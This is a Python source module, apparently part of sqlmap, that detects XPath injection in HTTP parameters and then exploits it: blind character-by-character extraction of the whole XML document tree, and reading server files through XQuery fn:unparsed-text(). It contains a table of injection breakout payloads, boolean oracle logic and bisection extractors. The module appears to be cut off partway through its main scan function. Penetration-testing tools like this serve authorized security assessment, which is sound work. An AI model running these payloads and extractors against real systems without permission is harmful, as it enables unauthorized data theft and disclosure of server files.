#!/usr/bin/env python

"""
Copyright (c) 2006-2026 sqlmap developers (https://sqlmap.org)
See the file 'LICENSE' for copying permission
"""

import re
import time

from collections import namedtuple

from lib.core.common import beep
from lib.core.common import dataToOutFile
from lib.core.common import randomStr
from lib.core.common import removeReflectiveValues
from lib.core.common import urldecode
from lib.core.convert import getBytes
from lib.core.convert import getUnicode
from lib.core.data import conf
from lib.core.data import logger
from lib.core.enums import CUSTOM_LOGGING
from lib.core.enums import PLACE
from lib.utils.nonsql import INCONCLUSIVE_MARK
from lib.utils.nonsql import userDecision
from lib.utils.nonsql import InconclusiveError
from lib.utils.nonsql import resolveBit
from lib.utils.nonsql import stripReflection
from lib.utils.nonsql import sqlErrorPresent
from lib.utils.nonsql import blockedStatus
from lib.utils.nonsql import evaluated
from lib.utils.nonsql import customPostOriginalValue
from lib.utils.nonsql import customPostPayload
from lib.utils.nonsql import ratio as _ratio
from lib.utils.nonsql import twinOperands
from lib.utils.nonsql import userOracleActive
from lib.utils.nonsql import skipParameter
from lib.core.settings import UPPER_RATIO_BOUND
from lib.core.settings import XPATH_CHAR_MAX
from lib.core.settings import XPATH_CHAR_MIN
from lib.core.settings import XPATH_ERROR_REGEX
from lib.core.settings import XPATH_ERROR_SIGNATURES
from lib.core.settings import XPATH_MAX_DEPTH
from lib.core.settings import XPATH_MAX_LENGTH
from lib.core.settings import XQUERY_CAPABILITY_PROBES
from lib.core.settings import XQUERY_FILE_READ
from lib.core.settings import XQUERY_FILE_HARVEST
from lib.core.settings import XQUERY_HARVEST_CHARS
from lib.core.settings import XQUERY_MAX_FILE_LENGTH
from lib.request.connect import Connect as Request
from lib.utils.xrange import xrange
from lib.utils.nonsql import quote as _quote


SENTINEL = randomStr(length=10, lowercase=True)


XPATH_PLACES = (PLACE.GET, PLACE.POST, PLACE.CUSTOM_POST)

# Each detection breakout is paired with a false variant and an (optional) extraction
# boundary.  The boundary carries a prefix/suffix pair that wraps the extraction
# predicate so the surrounding template stays syntactically valid.
#
# Breakouts are listed in detection-priority order: function-argument closers first,
# then simple string, double-quoted, union wildcard, and bare numeric/boolean.

_BREAKOUT_TABLE = (
    # (breakout,                               false_variant,                        extraction_prefix, extraction_suffix  )
    # -- function-argument (closes paren + string) ------------------------------------------------------------
    ("') or true() or ('",                     "') and false() and ('",               "') or ",          " or ('"),
    ("') or '1'='1' or ('",                    "') and '1'='2' and ('",              "') or ",          " or ('"),
    ("') or 1=1 or ('",                        "') and 1=2 and ('",                   "') or ",          " or ('"),
    # -- single-quoted string (suffix absorbs trailing quote; predicate decisive when original value unmatched)
    ("' or '1'='1",                            "' and '1'='2",                        "' or ",           " and '1'='1"),
    # (or predicate followed by further 'and' conditions, e.g. [name='<input>' and pass='..'])
    ("' or true() or '",                       "' and false() and '",                 "' or ",           " or '"),
    ("' or 1=1 or '",                          "' and 1=2 and '",                     "' or ",           " or '"),
    # -- AND context (single-quoted) -------------------------------------------------------------------------
    ("' and '1'='1",                           "' and '1'='2",                        "' and ",          " and '1'='1"),
    # -- double-quoted string (suffix absorbs trailing quote) -------------------------------------------------
    ('" or "1"="1',                            '" and "1"="2',                        '" or ',           ' and "1"="1'),
    ('" or true() or "',                       '" and false() and "',                 '" or ',           ' or "'),
    # -- double-quoted function-argument ---------------------------------------------------------------------
    ('") or true() or ("',                     '") and false() and ("',               '") or ',          ' or ("'),
    # -- union wildcard (detection-only, no extraction) ------------------------------------------------------
    ("']|//*|test['",                          None,                                  None,              None),
    # -- numeric / bare context (extraction uses 'and'; requires original value to not match anything) ----------
    (" or 1=1",                                " and 1=2",                            " and ",           ""),
    (" or true()",                             " and false()",                        " and ",           ""),
)

# Boundary: a verified injection boundary with an extraction prefix+suffix and an
# extractable flag.  Only extractable boundaries can drive tree-walking.
Boundary = namedtuple("Boundary", ("prefix", "suffix", "extractable"))

# Convenience lookups built from _BREAKOUT_TABLE
_BREAKOUT_FALSE_MAP = {}
_BREAKOUT_BOUNDARY = {}
_BREAKOUT_LIST = []
for _entry in _BREAKOUT_TABLE:
    _bk, _fv, _pfx, _sfx = _entry
    _BREAKOUT_LIST.append(_bk)
    _BREAKOUT_FALSE_MAP[_bk] = _fv
    if _pfx is not None:
        _BREAKOUT_BOUNDARY[_bk] = Boundary(_pfx, _sfx, True)
    else:
        _BREAKOUT_BOUNDARY[_bk] = None
XPATH_BREAKOUT_PREFIXES = tuple(_BREAKOUT_LIST)

Slot = namedtuple("Slot", ("place", "parameter", "backend", "oracle", "template", "payload", "boundary"))
Slot.__new__.__defaults__ = (None, None, None, None, None, None, None)




def _delim(place):
    return (conf.cookieDel or ';') if place == PLACE.COOKIE else (conf.paramDel or '&')


def _confParameters(place):
    try:
        return conf.parameters.get(place, "")
    except AttributeError:
        return conf.parameters[place] if place in conf.parameters else ""


def _originalValue(place, parameter):
    if place == PLACE.CUSTOM_POST:
        return customPostOriginalValue(place, parameter)
    for segment in _confParameters(place).split(_delim(place)):
        name, _, value = segment.partition('=')
        if name.strip() == parameter:
            return urldecode(value, convall=True)       # Note: encoded (back) in _send()
    return conf.paramDict.get(place, {}).get(parameter) or ""


def _replaceSegment(place, parameter, value):
    delimiter = _delim(place)
    raw = _confParameters(place)
    retVal, replaced = [], False

    for part in raw.split(delimiter):
        name, _, _ = part.partition('=')
        if not replaced and name.strip() == parameter:
            retVal.append("%s=%s" % (name, value))
            replaced = True
        else:
            retVal.append(part)

    if not replaced:
        retVal = []
        for name, oldValue in conf.paramDict.get(place, {}).items():
            retVal.append("%s=%s" % (name, value if name == parameter else oldValue))

    return delimiter.join(retVal)


def _send(place, parameter, value):
    """Issue a single HTTP request with the target parameter set to `value`.
    Temporarily mutates conf.parameters so sqlmap's normal request machinery
    (URL construction, cookies, headers, encodings) is fully preserved."""

    if conf.delay:
        time.sleep(conf.delay)

    old_params = conf.parameters.get(place, "")
    kwargs = {"raise404": False, "silent": True}
    if place == PLACE.CUSTOM_POST:
        payload = customPostPayload(place, parameter, value)
        if payload is None:
            return None
        kwargs["post"] = payload
    else:
        # Note: URL encoded value (raw '+', '&', '%' would be misinterpreted), as with other non-SQL engines (e.g. OData)
        conf.parameters[place] = _replaceSegment(place, parameter, _quote(value, safe=""))

    try:
        if conf.verbose >= 3:
            logger.log(CUSTOM_LOGGING.PAYLOAD, "%s=%s" % (parameter, value))
        page, _, code = Request.getPage(**kwargs)
        # Strip the payload back out before anyone compares pages. An endpoint that ECHOES the parameter
        # differs between any two probes simply because the two payloads differ - which satisfies a
        # true/false differential, and even the XPath-only confirm battery, without a single expression
        # ever being evaluated. That reported XSLT (and plain reflective) endpoints as XPath-injectable.
        # On a genuinely blind target the payload is not in the page, so this is a no-op.
        # Two layers on purpose: sqlmap's scan-wide heuristic (which can switch itself off) AND a plain
        # deterministic strip that cannot. See stripReflection().
        page = stripReflection(removeReflectiveValues(page, value, suppressWarning=True), value)
        # A transport failure or a BLOCKED/ERROR status (5xx, 403/429 WAF/rate-limit) is NOT a usable
        # oracle sample: returning "" for it would let a one-sided failure fake a true/false divergence
        # (an empty body cannot be told apart from a dead connection). Signal it as None -> the boolean
        # routines and the extraction oracle already reject None, so it can never decide a bit.
        if blockedStatus(code):
            return None
        return page or ""
    except Exception as ex:
        logger.debug("XPath probe request failed: %s" % getUnicode(ex))
        return None
    finally:
        if place != PLACE.CUSTOM_POST:
            conf.parameters[place] = old_params


def _isError(page):
    # an XPath parser error OR a recognized SQL/DBMS error marks a response as NOT a valid boolean
    # template. The SQL/DBMS guard (reusing sqlmap's errors.xml via htmlParser + the generic
    # `SQL (warning|error|syntax)` marker) is essential: a break-out like `*` or `') or ...` trips a
    # DBMS syntax error on a SQL-injectable parameter, and that error page merely differs from a
    # normal page - which would otherwise fake a boolean oracle and misreport SQLi as XPath.
    page = getUnicode(page or "")
    return bool(re.search(XPATH_ERROR_REGEX, page)) or sqlErrorPresent(page)


def _backendFromError(page):
    page = getUnicode(page or "")
    for backend, regex in XPATH_ERROR_SIGNATURES:
        if re.search(regex, page):
            return backend
    # ONLY an actual XPath parser error names a (generic) XPath back-end - never a SQL/DBMS error
    # (which _isError also flags now, but must not be attributed to XPath here)
    return "Generic XPath" if re.search(XPATH_ERROR_REGEX, page) else None


def _probeBackendByParserError(place, parameter):
    """Probe for XPath parser errors to obtain a backend hint.
    This is NOT authoritative detection -- only a boolean oracle confirms injection."""

    original = _originalValue(place, parameter) or "x"
    normal = _send(place, parameter, original)

    for suffix in ("'", '"', "')", '")', "]", "|"):
        payload = original + suffix
        broken = _send(place, parameter, payload)

        if not normal or _ratio(normal, broken) >= UPPER_RATIO_BOUND:
            continue

        backend = _backendFromError(broken)
        if backend and not _isError(normal):
            return backend, payload

    return None, None


def _boolean(truthy, falsy):
    """Return the reproducible true page when true/false probes diverge.
    Both true AND false pages must be independently reproducible."""

    truePage = truthy()
    if truePage is None or _isError(truePage):
        return None

    truePage2 = truthy()
    if _ratio(truePage, truePage2) < UPPER_RATIO_BOUND:
        return None

    falsePage = falsy()
    if falsePage is None or _isError(falsePage):
        return None

    falsePage2 = falsy()
    if _ratio(falsePage, falsePage2) < UPPER_RATIO_BOUND:
        return None

    # honor an explicit user oracle (--string/--not-string/--regexp) over raw similarity
    if userOracleActive():
        return truePage if (userDecision(truePage) is True and userDecision(falsePage) is False) else None

    if _ratio(truePage, falsePage) < UPPER_RATIO_BOUND:
        return truePage

    return None


def _makePayload(original, boundary, predicate):
    """Construct a payload by inserting `predicate` into the verified boundary."""
    if boundary.suffix:
        return "%s%s%s%s" % (original, boundary.prefix, predicate, boundary.suffix)
    return "%s%s%s" % (original, boundary.prefix, predicate)


# XPath 1.0-only boolean predicates: each pair differs ONLY in the XPath construct and flips
# true/false on a real XPath engine, while a SQL back-end errors on all of them (no divergence).
# A battery (not one primitive) survives an injection context that rejects any single function.
# DELIBERATELY EXCLUDED after live testing: substring() (MySQL also has it -> would false-positive)
# and anything using '/*' (a SQL comment opener). Validated SQL-safe on the karlobag MySQL junkyard.
_XPATH_PREDICATES = (
    ("string-length('ab')=2",     "string-length('ab')=3"),
    ("normalize-space(' a ')='a'", "normalize-space(' a ')='z'"),
    ("translate('ab','a','x')='xb'", "translate('ab','a','x')='zz'"),
)


def _xpathConfirm(place, parameter, original, boundary):
    """Confirm the injection context actually evaluates XPath, not SQL. The `' or '1'='1` break-out
    family is IDENTICAL to classic SQL injection, so without a positive XPath-only proof a SQL-
    injectable parameter would false-positive as XPath. Try the whole battery (wrapped in the SAME
    verified boundary); ANY member that flips true/false proves an XPath parser.

    Note: an OR-style boundary needs a non-matching base (just like the extraction), as otherwise the
    original value that matches something (i.e. the usual case) keeps both sides true."""
    original = _extractionBase(original, boundary)
    for truePred, falsePred in _XPATH_PREDICATES:
        truePayload = _makePayload(original, boundary, truePred)
        falsePayload = _makePayload(original, boundary, falsePred)
        if _boolean(lambda p=truePayload: _send(place, parameter, p),
                    lambda p=falsePayload: _send(place, parameter, p)) is not None:
            return True
    return False


def _evaluated(place, parameter, template, falsePayload, wrap):
    """Requires that a further (textually different) comparison acts the same"""

    def twin():
        first, second = twinOperands()
        return _send(place, parameter, wrap("%s>%s" % (first, second))), _send(place, parameter, wrap("%s>%s" % (second, first)))

    return evaluated(template, _send(place, parameter, falsePayload) or "", twin, _isError)


def _detectBoolean(place, parameter):
    """Return (template, payload, boundary) for boolean-blind XPath injection.
    boundary is None for detection-only breakouts (wildcard, union)."""

    original = _originalValue(place, parameter) or ""

    for breakout in XPATH_BREAKOUT_PREFIXES:
        truePayload = original + breakout
        falseVariant = _BREAKOUT_FALSE_MAP.get(breakout)
        if not falseVariant:
            continue

        falseSpecific = original + falseVariant
        template = _boolean(lambda p=truePayload: _send(place, parameter, p),
                            lambda p=falseSpecific: _send(place, parameter, p))
        if template:
            boundary = _BREAKOUT_BOUNDARY.get(breakout)
            # an extractable (boundary-carrying) break-out shares its syntax with SQL injection;
            # require an XPath-specific confirm before accepting it, else keep looking
            if boundary:
                # Note: page has to come from the same boundary, as e.g. ' or 1=1' matches everything, while ' and 1=1' matches only the original record
                wrap = lambda _, boundary=boundary: _makePayload(_extractionBase(original, boundary), boundary, _)
                if not (_evaluated(place, parameter, _send(place, parameter, wrap("true()")) or "", wrap("false()"), wrap) and _xpathConfirm(place, parameter, original, boundary)):
                    continue
            return template, truePayload, boundary

    # NOTE: no bare `*`-vs-sentinel wildcard fallback. A wildcard that returns more rows than a random
    # term is normal search behavior, not proof of an XPath query-boundary escape, and it carries no
    # boundary to confirm XPath (vs SQL) or to drive extraction. Detection rests only on an XPath-
    # confirmed boolean break-out (above).
    return None, None, None


def _isPasswordParam(parameter):
    parameter = getUnicode(parameter or "").lower()
    return any(_ in parameter for _ in ("pass", "pwd", "secret", "pin", "cred", "key", "token", "auth"))


def _fingerprintByError(backend):
    if not backend:
        return None
    for name, _ in XPATH_ERROR_SIGNATURES:
        if name in backend:
            return name
    return backend


def _xpathQuote(s):
    """Quote a string for an XPath string literal, choosing the delimiter that
    requires no escaping. When both quotes appear, use concat()."""

    s = getUnicode(s)
    if "'" not in s:
        return "'%s'" % s
    if '"' not in s:
        return '"%s"' % s
    # both quote types present: use concat() with " as outer delimiter
    return "concat(%s)" % ", '\"', ".join('"%s"' % part for part in s.split('"'))


def _extractionBase(original, boundary):
    """The base value the EXTRACTION payloads use (and therefore the base the oracle must be
    calibrated with). An OR-style boundary is always-true whenever the original branch matches, so
    extraction replaces the base with a non-matching SENTINEL; an AND-style boundary needs the
    original branch to match, so it keeps the original. Calibrating with a different base than
    extraction uses was the reviewer's core defect."""
    return SENTINEL if " or " in (boundary.prefix or "") else (original or "x")


class _XPathPayloadBuilder(object):
    """Build XPath boolean predicates for blind tree-walking using the verified
    injection boundary from detection. Each method returns a complete payload."""

    def __init__(self, original, boundary):
        self.original = original or "x"
        self.boundary = boundary

    def _make(self, predicate):
        return _makePayload(self.original, self.boundary, predicate)

    def nameStartsWith(self, path, prefix):
        return self._make("starts-with(name(%s),%s)" % (path, _xpathQuote(prefix)))

    def nameLength(self, path, length):
        return self._make("string-length(name(%s))=%d" % (path, length))

    def childCount(self, path, count):
        return self._make("count(%s/*)>=%d" % (path, count))

    def attributeCount(self, path, count):
        return self._make("count(%s/@*)>=%d" % (path, count))

    def attributeNameStartsWith(self, path, index, prefix):
        return self._make("starts-with(name(%s/@*[%d]),%s)" % (path, index, _xpathQuote(prefix)))

    def attributeValueStartsWith(self, path, index, prefix):
        return self._make("starts-with(string(%s/@*[%d]),%s)" % (path, index, _xpathQuote(prefix)))

    def textStartsWith(self, path, prefix):
        return self._make("starts-with(string(%s),%s)" % (path, _xpathQuote(prefix)))

    def stringLengthAtLeast(self, target, n):
        return self._make("string-length(%s)>=%d" % (target, n))

    def charPresent(self, target, pos, literal=None):
        # True when the character at 1-based position `pos` of `target` belongs to
        # the known ordered charset (so its index can be resolved by bisection).
        return self._make("contains(%s,substring(%s,%d,1))" % (literal or _CS_LITERAL, target, pos))

    def charIndexAtLeast(self, target, pos, n, literal=None):
        # The 0-based index of a charset member equals the length of the charset
        # prefix preceding it (XPath 1.0 has no lexicographic '<', but
        # string-length(substring-before(...)) yields a number we can bisect on).
        return self._make("string-length(substring-before(%s,substring(%s,%d,1)))>=%d" % (literal or _CS_LITERAL, target, pos, n))

    def predicate(self, expression):
        """Send an arbitrary boolean expression through the verified boundary (XQuery capability probes)."""
        return self._make(expression)


def _makeOracle(place, parameter, boundary, base):
    """Build an extraction oracle by RECALIBRATING true/false models from the FINAL extraction base +
    boundary - the SAME base the _XPathPayloadBuilder uses for every later predicate (SENTINEL for an
    OR-style boundary, the original value for an AND-style one). Calibrating with the original value
    while extraction ran with SENTINEL made the models mismatch the actual probes. Send the boundary's
    own `true()` / `false()` predicates on that base, reproduce each, require them SEPARABLE; else
    return None so extraction is disabled rather than emitting fabricated data."""

    cache = {}

    def request(payload):
        # Cache ONLY usable responses. A transient failure (timeout / 429 / intermittent 5xx / reset)
        # must never be cached as if it were the answer - it would freeze a wrong bit for every later
        # bisection step. An unusable response is re-sent on the next call instead.
        if payload not in cache:
            page = _send(place, parameter, payload)
            if page is not None and not _isError(page):
                cache[payload] = page
            return page
        return cache[payload]

    truePayload = _makePayload(base, boundary, "true()")
    falsePayload = _makePayload(base, boundary, "false()")
    trueModel = request(truePayload)
    falseModel = request(falsePayload)

    # both models must be present, non-error, independently reproducible, and separable
    if trueModel is None or falseModel is None or _isError(trueModel) or _isError(falseModel):
        return None
    if _ratio(trueModel, _send(place, parameter, truePayload)) < UPPER_RATIO_BOUND:
        return None
    if _ratio(falseModel, _send(place, parameter, falsePayload)) < UPPER_RATIO_BOUND:
        return None
    if _ratio(trueModel, falseModel) >= UPPER_RATIO_BOUND:      # indistinguishable -> can't extract
        return None

    def extract(payload):
        # A transport failure / blocked / error response is UNKNOWN, not False: route even a missing
        # initial sample through resolveBit(), which re-sends and ultimately raises InconclusiveError
        # (so the value aborts) rather than pre-deciding a False bit that corrupts the bisection.
        page = request(payload)
        usable = page if (page is not None and not _isError(page)) else None

        def fresh():
            p = _send(place, parameter, payload)
            return None if (p is None or _isError(p)) else p
        return resolveBit(usable, trueModel, falseModel, fresh)

    def oracle(payload):
        return extract(payload)

    oracle.extract = extract
    oracle.template = trueModel
    oracle.falsePage = falseModel
    oracle.cache = cache
    return oracle


# Frequency-ordered charset for blind character extraction.
# Excludes characters that are problematic inside of a (XPath/XQuery) string literal.
_META_CHARS = ("'", '"', '&')
_META_ORDS = set(ord(_) for _ in _META_CHARS)
_FREQ = (tuple(xrange(ord('a'), ord('z') + 1)) +
         tuple(xrange(ord('A'), ord('Z') + 1)) +
         tuple(xrange(ord('0'), ord('9') + 1)) +
         tuple(ord(_) for _ in "@._-+ /"))
_CHARSET = []
for _ in _FREQ:
    if XPATH_CHAR_MIN <= _ <= XPATH_CHAR_MAX and _ not in _META_ORDS and _ not in _CHARSET:
        _CHARSET.append(_)
for _ in xrange(XPATH_CHAR_MIN, XPATH_CHAR_MAX + 1):
    if _ not in _META_ORDS and _ not in _CHARSET:
        _CHARSET.append(_)

# Codepoint-ordered charset used by the binary-search extractor. Ordering here MUST match
# the literal string `_CS_LITERAL` so that a recovered index maps back to the right character.
_CS_ORDS = [_ for _ in xrange(XPATH_CHAR_MIN, XPATH_CHAR_MAX + 1) if _ not in _META_ORDS]
_CS_LITERAL = _xpathQuote("".join(chr(_) for _ in _CS_ORDS))


def _inferValue(oracle, builder, path, getter, maxLen=XPATH_MAX_LENGTH):
    """Blindly infer a string value at `path` using `getter(builder, path, prefix)`.
    Returns the recovered value or None."""

    value = ""
    probes = 0

    try:
        for _ in xrange(maxLen):
            found = False

            for cp in _CHARSET:
                candidate = value + chr(cp)
                probes += 1

                if oracle.extract(getter(builder, path, candidate)):
                    value = candidate
                    found = True
                    break

            if not found:
                break

            if value.endswith("   "):
                value = value.rstrip()
                break
    except InconclusiveError:
        # the oracle stayed ambiguous after retries -> ABORT this value rather than silently
        # truncate it with a wrong bit (returning None marks it unavailable, not fabricated)
        logger.warning("XPath extraction aborted for a value (responses still inconclusive after retries)")
        return None

    logger.debug("XPath blind inference: %d probes (length=%d)" % (probes, len(value)))
    return value if value else None


def _inferCount(oracle, builder, path, countFn, maxCount=128):
    """Binary search for a count value using predicate 'count(...)>=N'. Returns the count, or None
    when the oracle is inconclusive - NEVER 0, because a real 0 means 'this element is a leaf' and the
    tree walker would then fabricate scalar text for a node whose child count is actually UNKNOWN."""

    try:
        if not oracle.extract(countFn(builder, path, 1)):
            return 0

        lo, hi = 1, maxCount
        while lo < hi:
            mid = (lo + hi + 1) // 2
            if oracle.extract(countFn(builder, path, mid)):
                lo = mid
            else:
                hi = mid - 1
        return lo
    except InconclusiveError:
        # unknown must NOT collapse to 0 (that reads as a leaf); signal it so the walker marks the
        # node partial instead of inventing a structurally-plausible but wrong empty/leaf element
        logger.warning("XPath count inference aborted (responses still inconclusive after retries)")
        return None


def _inferString(oracle, builder, target, maxLen=XPATH_MAX_LENGTH, ords=None, literal=None):
    """Blindly recover the string value of XPath expression `target` (e.g.
    "name(/*)" or "string(/*[1]/@*[1])") using binary search.

    The length is bisected first, then each character is resolved by bisecting
    its index inside the ordered charset. This needs ~log2(len) requests per
    character versus the linear charset scan in _inferValue(), which matters a
    lot when walking a whole document tree. Characters excluded from the charset
    literal are checked one by one, while the rest (e.g. non-ASCII) is surfaced as
    '?' so the rest of the value is still recovered."""

    def _metaChar(pos):
        for char in _META_CHARS:
            try:
                if oracle.extract(builder.predicate("substring(%s,%d,1)=%s" % (target, pos, _xpathQuote(char)))):
                    return char
            except InconclusiveError:       # Note: e.g. a bare '&' inside of a literal is a syntax error in XQuery
                pass
        return "?"

    try:
        if not oracle.extract(builder.stringLengthAtLeast(target, 1)):
            return ""

        lo, hi = 1, maxLen
        while lo < hi:
            mid = (lo + hi + 1) // 2
            if oracle.extract(builder.stringLengthAtLeast(target, mid)):
                lo = mid
            else:
                hi = mid - 1
        length = lo

        chars = []
        probes = 0
        ords = ords or _CS_ORDS
        last = len(ords) - 1
        for pos in xrange(1, length + 1):
            probes += 1
            if not oracle.extract(builder.charPresent(target, pos, literal)):
                chars.append(_metaChar(pos) if literal is None else "?")
                continue

            clo, chi = 0, last
            while clo < chi:
                cmid = (clo + chi + 1) // 2
                probes += 1
                if oracle.extract(builder.charIndexAtLeast(target, pos, cmid, literal)):
                    clo = cmid
                else:
                    chi = cmid - 1
            chars.append(chr(ords[clo]))
    except InconclusiveError:
        # abort this value rather than emit a length/char chosen from an ambiguous bit
        logger.warning("XPath string inference aborted (responses still inconclusive after retries)")
        return None

    value = "".join(chars)
    logger.debug("XPath blind inference: %d probes (length=%d)" % (probes, length))
    return value


# File content carries bytes the XML-tree charset deliberately excludes (tab, newline, quotes, angle
# brackets). Recovering a file with those replaced by '?' would be worse than useless, so a file read gets
# its own charset. Tab and newline are produced with fn:codepoints-to-string() rather than an XML
# character reference: the payload travels in a query-string parameter, where a literal '&' would split
# it into two parameters. This literal is only ever used on the XQuery path, where the function exists.
_FILE_ORDS = [0x09, 0x0a] + [_ for _ in xrange(XPATH_CHAR_MIN, XPATH_CHAR_MAX + 1)]
# Built entirely from codepoints rather than a quoted string: the charset contains ', ", & and < , each of
# which is either illegal bare in an XQuery string literal ('&' -> "Invalid entity") or would need
# escaping that survives URL transport. fn:codepoints-to-string() takes the whole sequence and has none of
# those hazards.
_FILE_LITERAL = "codepoints-to-string((%s))" % ",".join(str(_) for _ in _FILE_ORDS)


def _probeXQuery(oracle, builder):
    """True when the injected expression reaches an XQuery / XPath 2.0+ processor rather than an XPath 1.0
    one. Each probe calls a function that does not exist in 1.0, so a positive answer is a capability the
    engine demonstrated - not an inference from an error string or a version banner.

    A second, NEGATIVE control matters here: an oracle that answers TRUE to everything would otherwise be
    read as 'XQuery'. The false control must come back false for the verdict to stand."""

    try:
        if oracle.extract(builder.predicate("string-join(('a','b'),'')='zz'")):
            return False        # answers true to a FALSE probe -> oracle is not discriminating
        for probe in XQUERY_CAPABILITY_PROBES:
            if oracle.extract(builder.predicate(probe)):
                return True
    except InconclusiveError:
        return False
    return False


def _xqueryFileRead(oracle, builder, path, quiet=False, maxLen=XQUERY_MAX_FILE_LENGTH):
    """Recover a text file through fn:unparsed-text() using the same blind bisection that walks the XML
    tree - the boundary is already proven, so this needs no new oracle. `quiet` suppresses the
    not-readable notice, because the proactive harvest expects most of its paths to be absent."""

    target = XQUERY_FILE_READ % _xpathQuote(path)
    try:
        if not oracle.extract(builder.predicate("string-length(%s)>0" % target)):
            if not quiet:
                logger.warning("XQuery file read: '%s' is empty or not readable" % path)
            return None
    except InconclusiveError:
        return None
    return _inferString(oracle, builder, target, maxLen=maxLen,
                        ords=_FILE_ORDS, literal=_FILE_LITERAL)


def _dumpFileRead(remoteFile, content):
    """Save an XQuery-read file to the output directory (parity with '--file-read')."""
    try:
        localPath = dataToOutFile(remoteFile, getBytes(content))
    except Exception as ex:
        logger.debug("could not save the XQuery-read file to disk: %s" % getUnicode(ex))
        localPath = None
    if localPath:
        conf.dumper.rFile([localPath])
    else:
        conf.dumper.singleString("XQuery file read ('%s'):\n%s" % (remoteFile, content))


def _walkTree(oracle, builder, path="/*", depth=0):
    """Recursively walk the XML tree from a given XPath expression.
    Returns a dict: {name, path, children, attributes, text} or None."""

    if depth > XPATH_MAX_DEPTH:
        return None

    name = _inferString(oracle, builder, "name(%s)" % path)
    if not name:
        return None

    logger.info("discovered element: '%s'" % name)

    # None => inconclusive (NOT a real count). An unknown child/attribute count must leave the node
    # PARTIAL: never treat unknown as a leaf (which would fabricate scalar text) or iterate a phantom
    # range - only enumerate when the count is a confirmed, positive integer.
    childCount = _inferCount(oracle, builder, path,
                             lambda b, p, c: b.childCount(p, c),
                             maxCount=32)
    if childCount is None:
        logger.warning("number of child nodes of element '%s' is inconclusive, so it is marked as partial" % name)
    elif childCount >= 32:
        logger.warning("element '%s' has at least 32 child nodes, so some of them might be omitted" % name)

    attrCount = _inferCount(oracle, builder, path,
                            lambda b, p, c: b.attributeCount(p, c),
                            maxCount=16)
    if attrCount is None:
        logger.warning("number of attributes of element '%s' is inconclusive, so some of them might be omitted" % name)
    elif attrCount >= 16:
        logger.warning("element '%s' has at least 16 attributes, so some of them might be omitted" % name)

    attributes = []
    for i in xrange(1, (attrCount or 0) + 1):
        attrName = _inferString(oracle, builder, "name(%s/@*[%d])" % (path, i))
        if not attrName:
            continue

        attrValue = _inferString(oracle, builder, "string(%s/@*[%d])" % (path, i))
        # None => inconclusive (aborted) attribute value; mark it visibly, don't blank it into ""
        shown = INCONCLUSIVE_MARK if attrValue is None else attrValue
        attributes.append({"name": attrName, "value": shown})
        logger.info("  attribute: @%s='%s'" % (attrName, shown))

    # only a CONFIRMED zero child count means "leaf" -> infer its scalar text; an unknown (None) count
    # must not be read as a leaf
    text = None
    if childCount == 0:
        text = _inferString(oracle, builder, "string(%s)" % path)

    children = []
    for i in xrange(1, (childCount or 0) + 1):
        childPath = "%s/*[%d]" % (path, i)
        child = _walkTree(oracle, builder, childPath, depth + 1)
        if child:
            children.append(child)

    # PARTIAL when a count is unknown (None) OR a cap was hit (>=32 children / >=16 attributes) - a
    # truncated node is not a complete one
    partial = (childCount is None or attrCount is None
               or (childCount is not None and childCount >= 32)
               or (attrCount is not None and attrCount >= 16))
    return {
        "name": name,
        "path": path,
        "children": children,
        "attributes": attributes,
        "text": text,
        "partial": partial,
    }


def _treeToTable(node):
    """Flatten a tree node to (columns, rows) for grid output. A node whose child/attribute count was
    inconclusive is flagged (Element name suffixed with ' [partial]') so the recovered structure is
    visibly distinguished from a fully-enumerated one."""

    columns = ["Path", "Element", "Attribute", "Value"]
    rows = []

    def _flatten(n, depth=0):
        path = n["path"]
        partial = n.get("partial")
        name = n["name"] + (" [partial]" if partial else "")
        # keep the bare element row when the node is PARTIAL (so a partial node with no recovered
        # attributes/children/text still appears - it must not be filtered away as if fully empty)
        rows.append([path, name, "", "[partial - enumeration inconclusive]" if partial else ""])
        for attr in n.get("attributes", []):
            rows.append([path, name, "@" + attr["name"], attr["value"]])
        if n.get("text"):
            rows.append([path, name, "text()", n["text"]])
        for child in n.get("children", []):
            _flatten(child, depth + 1)

    _flatten(node)
    return columns, [_ for _ in rows if _[3] or _[2] not in ("", "text()")]


def _grid(columns, rows):
    columns = [getUnicode(_) for _ in columns]
    rows = [[getUnicode(_) for _ in row] for row in rows]

    widths = []
    for index, column in enumerate(columns):
        width = len(column)
        for row in rows:
            if index < len(row):
                width = max(width, len(getUnicode(row[index])))
        widths.append(width)

    separator = "+-" + "-+-".join("-" * _ for _ in widths) + "-+"

    def line(cells):
        return "| " + " | ".join((getUnicode(cells[index]) if index < len(cells) else "").ljust(widths[index]) for index in xrange(len(columns))) + " |"

    return "\n".join([separator, line(columns), separator] + [line(row) for row in rows] + [separator])


def _dumpTable(title, columns, rows):
    if rows:
        conf.dumper.singleString("%s:\n%s" % (title, _grid(columns, rows)))


def xpathScan():
    global SENTINEL
    SENTINEL = randomStr(length=10, lowercase=True)

    debugMsg = "'--xpath' is self-contained: it detects XPath injection in HTTP "
    debugMsg += "parameters and walks the reachable XML document tree. SQL enumeration "
    debugMsg += "switches (--banner, --dbs, --tables, --users, --sql-query) are ignored"
    logger.debug(debugMsg)

    if not conf.paramDict:
        logger.error("no parameter(s) found for testing (e.g. provide GET parameters or option '--data')")
        return

    tested = found = 0
    slots = []

    for place in (_ for _ in XPATH_PLACES if _ in conf.paramDict):
        for parameter in list(conf.paramDict[place].keys()):
            if skipParameter(place, parameter):
                continue

            tested += 1
            logger.info("testing XPath injection on %s parameter '%s'" % (place, parameter))

            # Phase 1: Probe the XPath parser for a backend hint
            backendHint, _errorPayload = _probeBackendByParserError(place, parameter)
            if backendHint:
                backendHint = _fingerprintByError(backendHint)

            # Phase 2: Establish a boolean oracle (authoritative)
            template, payload, boundary = _detectBoolean(place, parameter)
            if template:
                if boundary and boundary.extractable:
                    backend = backendHint or "Generic XPath"
                    original = _originalValue(place, parameter) or ""
                    oracle = _makeOracle(place, parameter, boundary, _extractionBase(original, boundary))
                    found += 1
                    if conf.beep:
                        beep()
                    if oracle is None:
                        # detection is confirmed, but the extraction true/false models are not
                        # reliably separable - report the finding WITHOUT extracting (never emit
                        # fabricated tree data from an unstable oracle)
                        logger.info("%s parameter '%s' is vulnerable to XPath injection (back-end: '%s'), but "
                                    "data extraction is disabled (true and false responses are not reliably distinguishable)" % (place, parameter, backend))
                        conf.dumper.singleString("---\nParameter: %s (%s)\n    Type: XPath injection\n    Title: XPath boolean-based blind (extraction unavailable)\n    Payload: %s\n---" % (parameter, place, payload))
                        continue
